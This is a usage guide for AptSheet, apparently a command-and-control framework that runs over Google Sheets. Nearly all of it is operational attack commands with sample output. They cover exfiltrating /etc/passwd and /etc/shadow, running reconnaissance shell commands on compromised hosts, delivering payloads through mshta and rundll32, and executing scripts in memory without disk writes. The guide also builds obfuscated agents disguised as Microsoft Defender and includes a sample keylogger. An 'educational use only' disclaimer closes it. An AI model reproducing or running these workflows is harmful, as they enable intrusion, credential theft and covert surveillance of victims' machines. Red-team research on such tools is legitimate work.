# AptSheet - Usage Guide

Complete guide to running the AptSheet C2 framework.

---

## 🚀 Quick Start

### 1. Setup

```bash
# Clone/download project
cd aptsheet

# Install dependencies
pip install -r requirements.txt

# Configure credentials (see SETUP.md for details)
# Place service account JSON files in keys/ directory
```

### 2. Start C2 Server

```bash
# Terminal 1 - C2 Server
python3 server/server.py

# Or use CLI directly
python3 server/cli.py list
```

### 3. Run Agent

```bash
# Terminal 2 - Agent (using launcher)
python3 run_agent.py

# Or daemon mode
python3 run_agent.py --daemon

# Or one-time execution
python3 run_agent.py --once
```

---

## 📋 C2 Command Reference

### List Agents

```bash
python3 server/cli.py list
```

**Output:**
```
====================================================================================================
Agent ID     Hostname             OS                        Status     Last Beacon         
====================================================================================================
a1b2c3d4     laptop-01            Linux 5.15.0-76-generic   active     2026-06-05 14:30:25
e5f6g7h8     desktop-win          Windows 10                active     2026-06-05 14:30:18
====================================================================================================
Total: 2 agent(s)
```

### Show Agent Details

```bash
python3 server/cli.py show a1b2c3d4
```

**Output:**
```
================================================================================
Agent Details: a1b2c3d4e5f6g7h8
================================================================================
  Hostname:     laptop-01
  OS:           Linux 5.15.0-76-generic
  Status:       active
  Sheet ID:     1abc...xyz
  First Seen:   2026-06-05 12:00:00
  Last Beacon:  2026-06-05 14:30:25

Recent Heartbeats:
  ♥ 2026-06-05 14:30:25 - Status: active (CPU: 15%, MEM: 45%)
  ♥ 2026-06-05 14:30:10 - Status: active (CPU: 12%, MEM: 44%)
```

### Create Tasks

#### Download File (Exfiltrate)

```bash
python3 server/cli.py task a1b2c3d4 download /etc/passwd
```

#### Execute Shell Command

```bash
python3 server/cli.py task a1b2c3d4 shell "whoami"
python3 server/cli.py task a1b2c3d4 shell "uname -a"
python3 server/cli.py task a1b2c3d4 shell "netstat -tulpn"
```

#### System Information

```bash
python3 server/cli.py task a1b2c3d4 sysinfo
```

#### List Directory

```bash
python3 server/cli.py task a1b2c3d4 ls /home/user
python3 server/cli.py task a1b2c3d4 dir "C:\Users\user"
```

#### Get Current Directory

```bash
python3 server/cli.py task a1b2c3d4 pwd
```

---

## 🔥 Advanced: Payload Delivery (via Google Sheets)

### Upload Payload for LOLBin Execution

**Workflow:**
1. C2 uploads payload chunks to agent's Google Sheet
2. C2 creates execution task
3. Agent downloads from Sheet and executes via LOLBin

```bash
# Upload Windows executable
python3 server/cli.py upload-payload a1b2c3d4 payload.exe --method mshta

# Upload DLL
python3 server/cli.py upload-payload a1b2c3d4 payload.dll --method rundll32

# Auto-detect method
python3 server/cli.py upload-payload a1b2c3d4 payload.exe --method auto
```

**LOLBin Methods:**
- `mshta` - Execute via mshta.exe (Windows)
- `rundll32` - Execute DLL via rundll32.exe (Windows)
- `powershell` - Execute via PowerShell (Windows)
- `auto` - Auto-detect based on file type

### Upload Script for Memory Execution

**Workflow:**
1. C2 uploads script chunks to agent's Google Sheet
2. Script executes in memory (no disk writes)
3. Perfect for stealthy operations

```bash
# Upload Python script
python3 server/cli.py upload-script a1b2c3d4 script.py --type python

# Upload PowerShell script (Windows)
python3 server/cli.py upload-script a1b2c3d4 script.ps1 --type powershell

# Upload Bash script (Linux/macOS)
python3 server/cli.py upload-script a1b2c3d4 script.sh --type bash
```

**Script Types:**
- `python` - Python script (cross-platform)
- `powershell` - PowerShell script (Windows)
- `bash` - Bash script (Linux/macOS)

---

## 📥 Retrieve Exfiltrated Files

### Retrieve from All Agents

```bash
python3 server/cli.py retrieve
```

### Retrieve from Specific Agent

```bash
python3 server/cli.py retrieve --agent a1b2c3d4
```

**Output:**
```
[*] Retrieving files from 1 agent(s)...

--- Agent: laptop-01 (a1b2c3d4) ---
  [+] Reconstructed: /etc/passwd → reconstructed/a1b2c3d4_passwd
  [+] Reconstructed: /etc/hosts → reconstructed/a1b2c3d4_hosts
  Reconstructed: 2 file(s)

[+] Total reconstructed: 2 file(s)
```

### List Reconstructed Files

```bash
python3 server/cli.py files
```

**Output:**
```
====================================================================================================
Filename                                                     Size           
====================================================================================================
a1b2c3d4_passwd                                              2.5 KB
a1b2c3d4_hosts                                               1.2 KB
e5f6g7h8_config.json                                         450 bytes
====================================================================================================
Total: 3 file(s)
```

---

## 🖥️ Web UI Dashboard

### Start Web UI

```bash
python3 server/web_ui.py
```

**Access:** http://127.0.0.1:5000

### Features

- 📊 **Dashboard** - Real-time agent statistics
- 👥 **Agent List** - View all registered agents
- 📋 **Task Management** - Create and monitor tasks
- 📁 **File Browser** - View reconstructed files
- 🔨 **Agent Builder** - Build standalone executables

### Builder Interface

**URL:** http://127.0.0.1:5000/builder

**Features:**
- Select platform (Windows/Linux/macOS)
- Choose obfuscation level (1-3)
- Configure stealth mode
- Download built agents
- View build history

---

## 🛠️ Agent Builder (Standalone Executables)

### Build via CLI

```bash
# Build for Windows with maximum stealth
python3 builder/build_cli.py build \
  --platform windows \
  --master-sheet YOUR_SHEET_ID \
  --obfuscation 3 \
  --stealth \
  --metadata-template microsoft_defender \
  --name MsMpEng

# Build for current platform
python3 builder/build_cli.py build \
  --platform current \
  --master-sheet YOUR_SHEET_ID

# Build for all platforms
python3 builder/build_cli.py build \
  --all-platforms \
  --master-sheet YOUR_SHEET_ID \
  --obfuscation 2
```

### Build Output

```
build_output/dist/
├── agent_windows_x64_20260605_123456.exe
├── agent_windows_x64_20260605_123456.json
├── agent_linux_x64_20260605_123457
└── agent_darwin_x64_20260605_123458
```

---

## 🔍 Monitoring & Debugging

### Check Agent Status

```bash
# Show detailed agent info
python3 server/cli.py show a1b2c3d4

# Watch server logs
python3 server/server.py
# Press Ctrl+C to stop
```

### Agent Logs

When running agent manually, you'll see:

```
============================================================
    AptSheet Agent - Educational C2 Framework
============================================================

[+] Agent initialized successfully
[+] Agent ID: a1b2c3d4e5f6g7h8
[+] Sheet ID: 1abc...xyz

[*] Entering main loop...
[*] Task polling interval: 30s
[*] Heartbeat interval: 60s

[*] Waiting for tasks from C2...

[♥] Heartbeat sent (CPU: 15%, MEM: 45%)
[*] Polling for tasks...
[+] Task found: task_12345678
[*] Executing task: download
[+] Task completed: task_12345678
```

---

## 🎯 Common Workflows

### Workflow 1: Exfiltrate Sensitive Files

```bash
# 1. Task agent to download file
python3 server/cli.py task a1b2c3d4 download /etc/shadow

# 2. Wait for agent to execute (polls every 30s)
# Agent will chunk and upload to Google Sheets

# 3. Retrieve and reconstruct
python3 server/cli.py retrieve --agent a1b2c3d4

# 4. View reconstructed file
cat reconstructed/a1b2c3d4_shadow
```

### Workflow 2: Run Reconnaissance Commands

```bash
# System info
python3 server/cli.py task a1b2c3d4 sysinfo

# Network connections
python3 server/cli.py task a1b2c3d4 shell "netstat -tulpn"

# Running processes
python3 server/cli.py task a1b2c3d4 shell "ps aux"

# Environment variables
python3 server/cli.py task a1b2c3d4 shell "env"

# Retrieve results
python3 server/cli.py retrieve --agent a1b2c3d4
```

### Workflow 3: Deploy Payload Stealthily

```bash
# 1. Build payload locally
# (create payload.exe)

# 2. Upload via Google Sheets
python3 server/cli.py upload-payload a1b2c3d4 payload.exe --method mshta

# 3. Monitor execution
python3 server/cli.py show a1b2c3d4

# Output shows:
# - Payload uploaded to Google Sheets (chunked)
# - Task created for agent
# - Agent will download and execute via mshta.exe
# - Result uploaded back to Sheets
```

### Workflow 4: Memory-Only Script Execution

```bash
# 1. Create Python script
cat > keylogger.py <<'EOF'
from pynput import keyboard
import time

def on_press(key):
    print(f"{key} pressed")

listener = keyboard.Listener(on_press=on_press)
listener.start()
time.sleep(60)
listener.stop()
EOF

# 2. Upload for memory execution (no disk writes!)
python3 server/cli.py upload-script a1b2c3d4 keylogger.py --type python

# 3. Script executes in memory
# No files written to disk
# Stealthier than traditional payload
```

---

## ⚠️ Troubleshooting

### Agent Won't Register

**Check:**
1. Credentials are correct (`AGENT_CREDENTIALS` in config.py)
2. Service account has Editor access to master sheet
3. Google Sheets API is enabled
4. Network allows connections to sheets.googleapis.com

```bash
# Test connection
python3 -c "from common.sheet_manager import MasterSheetManager; from common.config import AGENT_CREDENTIALS, MASTER_SHEET_ID; m = MasterSheetManager(AGENT_CREDENTIALS, MASTER_SHEET_ID); print('OK')"
```

### Tasks Not Executing

**Check:**
1. Agent is running and polling
2. Agent shows "Polling for tasks..." messages
3. Task was created successfully
4. No errors in agent logs

```bash
# Verify task was created
python3 server/cli.py show a1b2c3d4
# Should show task in "Recent Tasks" section
```

### File Reconstruction Fails

**Check:**
1. All chunks were uploaded
2. Chunks have correct session_id
3. Chunks are in order (chunk_index)

```bash
# Check raw data
python3 -c "
from server.agent_session import AgentSession
from common.config import C2_CREDENTIALS
session = AgentSession('AGENT_ID', 'SHEET_ID', 'host', 'os', 'time')
data = session.get_exfil_data()
for d in data:
    print(d)
"
```

### Import Errors

**Solution:** Always use the launcher scripts:

```bash
# ✅ Correct
python3 run_agent.py
python3 server/cli.py list
python3 server/server.py

# ❌ Wrong
python3 agent/agent.py  # May cause import errors
```

---

## 📚 Additional Documentation

- **[SETUP.md](SETUP.md)** - Initial setup and configuration
- **[ARCHITECTURE.md](ARCHITECTURE.md)** - System design
- **[C2_ARCHITECTURE.md](C2_ARCHITECTURE.md)** - Communication flow
- **[BUILDER_GUIDE.md](BUILDER_GUIDE.md)** - Building standalone agents
- **[STEALTH_GUIDE.md](STEALTH_GUIDE.md)** - Evasion techniques
- **[ARCHITECTURE_VALIDATION.md](ARCHITECTURE_VALIDATION.md)** - Validation report

---

## 🔒 Security Reminders

**EDUCATIONAL USE ONLY**

✅ **Authorized use:**
- Penetration testing with written permission
- Red team exercises
- Security research in lab environments

❌ **Prohibited:**
- Unauthorized system access
- Malware distribution
- Privacy violations

**Always:**
- Get written authorization
- Test in isolated environments
- Follow responsible disclosure
- Comply with local laws

---

## 🎯 Summary

**Basic Usage:**
```bash
# Start C2
python3 server/server.py

# Run Agent
python3 run_agent.py

# List agents
python3 server/cli.py list

# Create task
python3 server/cli.py task AGENT_ID download /etc/passwd

# Retrieve files
python3 server/cli.py retrieve
```

**Advanced Usage:**
```bash
# Upload payload via Google Sheets
python3 server/cli.py upload-payload AGENT_ID payload.exe --method mshta

# Upload script for memory execution
python3 server/cli.py upload-script AGENT_ID script.py --type python

# Build standalone agent
python3 builder/build_cli.py build --platform windows --stealth
```

---

**Maintained by:** Matisse, Maria, Johannes  
**Version:** 2.0  
**Last Updated:** 2026-06-05
